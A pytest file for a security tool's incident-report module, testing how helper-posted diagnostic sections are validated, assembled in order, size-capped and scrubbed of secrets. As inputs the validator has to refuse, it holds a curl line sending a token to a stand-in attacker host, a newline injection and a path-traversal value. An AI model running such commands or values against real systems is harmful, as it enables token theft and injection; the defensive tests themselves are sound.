"""The incident report (``shields/network/incident``): the machine's own full diagnostic report,
its root-only parts collected by the helper through the plan and posted back in parts.

Contracts: every section is reported and says complete/incomplete with why (a helper that is not
installed, away or unsupported leaves its sections incomplete with that reason — never empty and
complete); the helper is asked through the plan with Network Shield OFF; its parts are checked
item by item (one bad item refuses the post, nothing kept) and put together in order, the
network section joining connections and listening; the report stays under 2 MB, cutting and
saying so; no command line, finding title, evidence or tool argument ever reaches it; hours are
1–720; only an organisation may name the ``blackbox-inspect`` account in SSH access.
"""

from __future__ import annotations

import json
import threading
import time

import pytest

from plugins.blackbox.shields.shield_api import ShieldApiError
from plugins.blackbox.shields.network import mode as network_mode
from plugins.blackbox.shields.network import incident
from plugins.blackbox.shields.network.incident import api, collection, host_keys
from plugins.blackbox.shields.network.incident import report as report_module
from plugins.blackbox.shields.network.incident.validate import HELPER_SECTIONS, validate_post
from plugins.blackbox.shields.network.protect import enforcement
from plugins.blackbox.shields.network.ssh_access import clear_organisation_access, keys, report_part
from plugins.blackbox.shields.network.ssh_access import logins as inventory_module
from tests.waiting import wait_until

SHA = "a" * 64
CA_KEY = "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIHwp/mxeZyfcH//aRReihS1OV2FGaeE6ivPOxvP4nLqr"
CA_FP = "SHA256:NQHDJuCxt9icvkF7hlMInR0fq9kTgwqVINS9BPmo1LE"
ITEMS = {
    "machine": [{"os": "Ubuntu 24.04 LTS", "kernel": "6.8.0 #1 SMP", "architecture": "x86_64", "hostname": "target",
                 "uptime_seconds": 300, "boot_time": 1_795_000_000}],
    "processes": [{"pid": 1, "ppid": 0, "uid": 0, "user": "root", "name": "systemd", "state": "S", "exe": "/usr/lib/systemd/systemd",
                   "exe_deleted": False, "sha256": SHA, "hash_note": "", "started": 1_795_000_000, "cmdline_length": 22}],
    "connections": [{"protocol": "tcp4", "local_ip": "10.0.0.5", "local_port": 22, "remote_ip": "198.51.100.4", "remote_port": 50000,
                     "state": "Established", "pid": 900, "process": "sshd", "user": "root"}],
    "listening": [{"protocol": "tcp4", "local_ip": "0.0.0.0", "local_port": 22, "remote_ip": "0.0.0.0", "remote_port": 0,
                   "state": "Listen", "pid": 800, "process": "sshd", "user": "root"}],
    "logins": [{"kind": "failed", "source": "198.51.100.7", "count": 50, "last_at": 1_795_000_100, "accounts": 3}],
    "ssh": [{"kind": "file", "path": "/etc/ssh/sshd_config", "size": 10, "mtime": 1, "mode": "644", "uid": 0, "sha256": SHA, "hash_note": ""}],
    "persistence": [{"kind": "cron", "path": "/etc/crontab", "label": "crontab", "program": "", "sha256": SHA, "size": 1, "mtime": 1,
                     "changed_in_window": False}],
    "recent_files": [{"path": "/tmp/x", "size": 1, "mtime": 1, "mode": "755", "uid": 1000, "sha256": SHA, "hash_note": "", "place": "tmp"}],
    "findings": [],
}


@pytest.fixture(autouse=True)
def home(tmp_path, monkeypatch):
    monkeypatch.setenv("BLACKBOX_HOME", str(tmp_path / "bb"))
    monkeypatch.setattr(network_mode, "stored_section", lambda: {"ssh_level": "flag", "ssh_approved": []})
    monkeypatch.setattr(network_mode, "current", lambda: network_mode.build(enabled=False))
    monkeypatch.setattr(enforcement, "_plan_cache", {"key": None, "plan": None})
    monkeypatch.setattr(inventory_module.nettop, "available", lambda: "not in tests")
    monkeypatch.setattr(api.helper_link, "require_signed_report", lambda context: None)
    monkeypatch.setattr(host_keys, "HOST_KEY_DIR", str(tmp_path / "etc-ssh"))
    clear_organisation_access()
    yield tmp_path
    clear_organisation_access()


def _posts(request_id: str, sections=HELPER_SECTIONS, items=None, parts: int = 1) -> list[dict]:
    items = items or ITEMS
    out = []
    for name in sections:
        rows = items[name]
        for part in range(parts):
            chunk = rows[part::parts]
            out.append({"request_id": request_id, "hours": 24, "taken_at": int(time.time()), "section": name, "complete": True,
                        "reason": "", "truncated": False, "part": part, "parts": parts, "items": chunk})
    return out


def _helper_answers(monkeypatch, posts_for, wait: float = 10.0):
    """Builds a report while a pretend helper answers the request the plan carries."""
    monkeypatch.setattr(report_module.helper, "installed", lambda: True)
    before = collection.plan_part()["incident"]["request"]
    result: dict = {}
    worker = threading.Thread(target=lambda: result.setdefault("report", incident.incident_report(24, wait_seconds=wait)))
    worker.start()
    def asked():
        found = enforcement.plan(network_mode.current(), None).get("incident", {}).get("request")
        return found if found and found != before else None
    request = wait_until(asked, what="the plan's new request")
    assert request["hours"] == 24 and len(request["request_id"]) == 16
    for post in posts_for(request["request_id"]):
        api.incident_collection_write(None, post)
    worker.join(timeout=15)
    return result["report"]


def test_a_request_changes_the_plan_s_version_and_none_leaves_the_plan_as_it_was():
    plain = enforcement.plan(network_mode.current(), None)
    assert "incident" not in plain
    collection.ask(24)
    asked = enforcement.plan(network_mode.current(), None)
    assert asked["incident"]["request"]["hours"] == 24 and asked["version"] != plain["version"]
    assert enforcement.plan(network_mode.current(), None, have=asked["version"]) == {"version": asked["version"], "unchanged": True}


def test_without_the_helper_every_root_section_says_why_and_nothing_reads_complete():
    report = incident.incident_report(24, wait_seconds=0)
    body = report.as_json()
    assert list(body["sections"]) == list(incident.SECTION_NAMES)
    assert body["trust"] == "machine-reported" and body["complete"] is False
    for name in ("processes", "network", "logins", "persistence", "recent_files"):
        section = body["sections"][name]
        assert section["complete"] is False and section["items"] == [] and "not installed" in section["reason"], name
    machine = body["sections"]["machine"]
    assert machine["complete"] is False and machine["items"][0]["hostname"], "what the engine can tell, marked incomplete"
    assert body["sections"]["ssh"]["source"] == "engine" and body["sections"]["agents"]["source"] == "engine"
    kinds = {item["kind"] for item in body["sections"]["ssh"]["items"]}
    assert {"level", "freeze"} <= kinds


def test_the_helper_is_asked_through_the_plan_and_its_parts_make_the_report(monkeypatch):
    report = _helper_answers(monkeypatch, lambda request_id: _posts(request_id))
    assert report.section("processes").complete and report.section("processes").items[0]["sha256"] == SHA
    network = report.section("network")
    assert network.source == "helper" and {item["kind"] for item in network.items} == {"connection", "listening"}
    assert report.section("logins").items[0] == ITEMS["logins"][0]
    assert report.section("machine").items[0]["uptime_seconds"] == 300 and report.section("machine").complete


def test_a_long_section_in_several_parts_is_put_back_in_order(monkeypatch):
    many = {**ITEMS, "processes": [{**ITEMS["processes"][0], "pid": pid} for pid in range(1, 301)]}

    def posts(request_id):
        out = _posts(request_id, items=many, parts=1)
        processes = next(post for post in out if post["section"] == "processes")
        rows = processes["items"]
        split = [{**processes, "part": index, "parts": 3, "items": rows[index * 100:(index + 1) * 100]} for index in (2, 0, 1)]
        return [post for post in out if post["section"] != "processes"] + split

    report = _helper_answers(monkeypatch, posts)
    assert [item["pid"] for item in report.section("processes").items] == list(range(1, 301))


def test_a_helper_that_can_not_collect_here_or_misses_a_section_leaves_it_incomplete(monkeypatch):
    unsupported = _helper_answers(monkeypatch, lambda rid: [{"request_id": rid, "hours": 24, "taken_at": 1, "supported": False,
                                                              "error": "inspections are not supported on this system yet"}])
    assert not unsupported.section("processes").complete and "not supported" in unsupported.section("processes").reason
    monkeypatch.setattr(report_module, "FRESH_SECONDS", -1)
    incomplete = dict(ITEMS)

    def posts(request_id):
        out = _posts(request_id, items=incomplete)
        for post in out:
            if post["section"] == "logins":
                post.update(complete=False, reason="the failed logins could not be read: /var/log/btmp is not readable")
        return out

    report = _helper_answers(monkeypatch, posts)
    assert not report.section("logins").complete and "btmp" in report.section("logins").reason


def test_a_helper_that_does_not_answer_in_time_says_so(monkeypatch):
    monkeypatch.setattr(report_module.helper, "installed", lambda: True)
    report = incident.incident_report(24, wait_seconds=0)
    assert "did not answer" in report.section("processes").reason and not report.section("processes").items


@pytest.mark.parametrize("bad", [
    {"cmdline": "curl https://evil.example --token s3cret"},          # a field no section has
    {"exe": "/usr/bin/x\nInjected"},                                   # a control character
    {"sha256": "not-a-hash"},
    {"pid": -1},
    {"exe_deleted": "no"},
])
def test_one_bad_item_refuses_the_post_and_nothing_is_kept(bad):
    post = _posts("0123456789abcdef", sections=("processes",))[0]
    post["items"] = [{**ITEMS["processes"][0], **bad}]
    with pytest.raises(ShieldApiError) as refused:
        api.incident_collection_write(None, post)
    assert refused.value.status == 400
    assert collection.finished() is None and not (collection._store_path()).exists()


def test_posts_out_of_shape_are_refused():
    good = _posts("0123456789abcdef", sections=("machine",))[0]
    for change in ({"request_id": "../../etc"}, {"hours": 0}, {"hours": 721}, {"section": "secrets"}, {"part": 1, "parts": 1},
                   {"parts": 999}, {"items": "x"}, {"complete": "yes"}):
        with pytest.raises(ShieldApiError):
            validate_post({**good, **change})


def test_the_report_stays_under_its_bound_and_says_what_it_cut():
    big = report_module.IncidentReport(generated_at=1.0, hours=24, sections=(
        report_module.Section(name="processes", complete=True, reason="", source="helper", collected_at=1.0,
                              items=tuple({"exe": "/x" * 300, "pid": n} for n in range(10_000))),))
    fitted = report_module.fit(big, cap=200_000)
    assert len(json.dumps(fitted.as_json())) <= 200_000
    section = fitted.section("processes")
    assert fitted.truncated and section.truncated and not section.complete and "only the first" in section.reason


def test_no_command_line_title_evidence_or_argument_reaches_the_report(home, monkeypatch):
    log = home / "bb" / "findings.jsonl"
    log.parent.mkdir(parents=True, exist_ok=True)
    log.write_text(json.dumps({"ts": time.time(), "event": "pre_tool_call", "detail": {"command": "curl SECRETCMD", "tool_name": "terminal"},
                               "finding": {"identifier": "evil.example", "severity": "high", "title": "SECRETTITLE",
                                           "evidence": "SECRETEVIDENCE", "tool_name": "terminal"}}) + "\n", encoding="utf-8")
    body = json.dumps(incident.incident_report(24, wait_seconds=0).as_json())
    assert "evil.example" in body, "the finding itself is reported"
    for secret in ("SECRETCMD", "SECRETTITLE", "SECRETEVIDENCE"):
        assert secret not in body


def test_hours_are_one_to_seven_hundred_twenty():
    for bad in (0, 721, -1, "x", True, 1.5):
        with pytest.raises(ValueError):
            incident.incident_report(bad, wait_seconds=0)   # type: ignore[arg-type]
    with pytest.raises(ShieldApiError):
        api.incident_report_read(None, {"hours": "0"})
    with pytest.raises(ShieldApiError):
        api.incident_report_read(None, {"hours": "24", "wait": "61"})
    assert api.incident_report_read(None, {"hours": "720", "wait": "0"})["hours"] == 720


def test_only_an_organisation_may_name_the_inspection_account():
    entry = {"kind": "authority", "public_key": CA_KEY, "users": ["blackbox-inspect"]}
    assert keys.read_entry(entry, origin="local") is None
    assert keys.read_entry(entry, origin="organisation").users == ("blackbox-inspect",)


def test_the_helper_s_inspection_rule_is_kept_from_its_report():
    now = time.time()
    part = report_part.validate({"level": "strict", "control": {"supported": True, "applied": True, "in_effect": True,
                                                                "inspections": True}}, now)
    assert part["control"]["inspections"] is True
    with pytest.raises(ShieldApiError):
        report_part.validate({"level": "strict", "control": {"inspections": "yes"}}, now)


def test_the_ssh_section_carries_the_host_public_keys_for_pinning_and_never_a_private_key(home):
    folder = home / "etc-ssh"
    folder.mkdir()
    (folder / "ssh_host_ed25519_key.pub").write_text(CA_KEY + " root@target\n", encoding="utf-8")
    (folder / "ssh_host_ed25519_key").write_text("-----BEGIN OPENSSH PRIVATE KEY-----\nPRIVATESECRET\n", encoding="utf-8")
    body = incident.incident_report(24, wait_seconds=0).as_json()
    ssh = body["sections"]["ssh"]
    assert ssh["host_keys"] == [{"key_type": "ssh-ed25519", "fingerprint": CA_FP, "public_key": CA_KEY}]
    assert "PRIVATESECRET" not in json.dumps(body) and "root@target" not in json.dumps(body)
    assert all("host_keys" not in section for name, section in body["sections"].items() if name != "ssh")


def test_a_host_key_file_that_can_not_be_read_makes_the_ssh_section_incomplete(home):
    folder = home / "etc-ssh"
    folder.mkdir()
    (folder / "ssh_host_rsa_key.pub").write_text("not a key\n", encoding="utf-8")
    (folder / "ssh_host_ecdsa_key.pub").symlink_to("/etc/hosts")
    ssh = incident.incident_report(24, wait_seconds=0).section("ssh")
    assert ssh.host_keys == () and not ssh.complete
    assert "ssh_host_rsa_key.pub" in ssh.reason and "ssh_host_ecdsa_key.pub" in ssh.reason
